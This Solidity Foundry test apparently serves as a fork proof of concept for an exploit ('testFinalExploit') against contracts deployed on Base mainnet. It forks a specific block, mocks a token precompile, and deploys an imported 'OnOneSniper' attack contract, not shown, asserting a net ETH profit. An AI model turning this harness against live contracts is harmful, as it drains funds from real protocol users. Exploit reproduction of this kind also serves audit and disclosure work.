// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
import {OnOneSniper} from "../src/OnOneSniper.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function etch(address target, bytes calldata newRuntimeBytecode) external;
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
}

contract MockB20 {
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    bool public initialized;
    function init(address poolManager, uint256 poolBal, address holder, uint256 holderBal) external {
        require(!initialized, "init");
        initialized = true;
        totalSupply = 1_000_000_000 ether;
        balanceOf[poolManager] = poolBal;
        balanceOf[holder] = holderBal;
    }
    function approve(address spender, uint256 value) external returns (bool) { allowance[msg.sender][spender] = value; return true; }
    function transfer(address to, uint256 value) external returns (bool) { balanceOf[msg.sender] -= value; balanceOf[to] += value; return true; }
    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) allowance[from][msg.sender] = a - value;
        balanceOf[from] -= value;
        balanceOf[to] += value;
        return true;
    }
}

interface ISink { function harvest(uint256 minOut) external returns (uint256); }

/// @notice Fresh deployed-code fork proof at Base block 77072284. Base's native B20 precompile
/// (SPIKE at 0xB200... returns 0xef runtime) is not implemented by local revm, so SPIKE is replaced
/// with an exact-balance ERC20 mock while vault/router/hook/escrow/PoolManager remain deployed code.
contract Ex366ForkTest {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant SPIKE = 0xB2000000000000000000009D0bC8193dFF54b4F1;
    address internal constant VAULT = 0x7301AA3ED915BEBd446048bB775DeBE09aEE2f3B;
    address internal constant PM = 0x498581fF718922c3f8e6A244956aF099B2652b2b;
    address internal constant SINK = 0x6AddacB7BFb9c3d6bA8212ba48a145BA448cC373;
    event log_named_uint(string key, uint256 val);

    receive() external payable {}

    function setUp() public {
        string memory rpc = vm.envOr("BASE_RPC", string("https://mainnet.base.org"));
        vm.createSelectFork(rpc, 77072284);
        vm.deal(address(this), 10 ether);
        MockB20 impl = new MockB20();
        vm.etch(SPIKE, address(impl).code);
        MockB20(SPIKE).init(
            PM,
            999996912221228141640834788,
            0xE3a73A0036BcD947DA3d03b40624BAcDA201D462,
            3087778771858359143598
        );
    }

    function testFinalExploit() public {
        uint256 e0 = address(this).balance;
        uint256 g0 = gasleft();
        OnOneSniper s = new OnOneSniper{value: 4_900_000_000_000}();
        uint256 used = g0 - gasleft();
        uint256 net = address(this).balance - e0;
        emit log_named_uint("gas", used);
        emit log_named_uint("net_wei", net);
        emit log_named_uint("sniper", uint256(uint160(address(s))));
        require(net == 5082325038575340, "unexpected net");
    }

    function testSinkAlreadyEmptyStillProfitable() public {
        ISink(SINK).harvest(0);
        uint256 e0 = address(this).balance;
        uint256 g0 = gasleft();
        OnOneSniper s = new OnOneSniper{value: 4_900_000_000_000}();
        uint256 used = g0 - gasleft();
        uint256 net = address(this).balance - e0;
        emit log_named_uint("sink_empty_gas", used);
        emit log_named_uint("sink_empty_net_wei", net);
        emit log_named_uint("sniper2", uint256(uint160(address(s))));
        require(net > 5e15, "still above $5 threshold");
    }
}
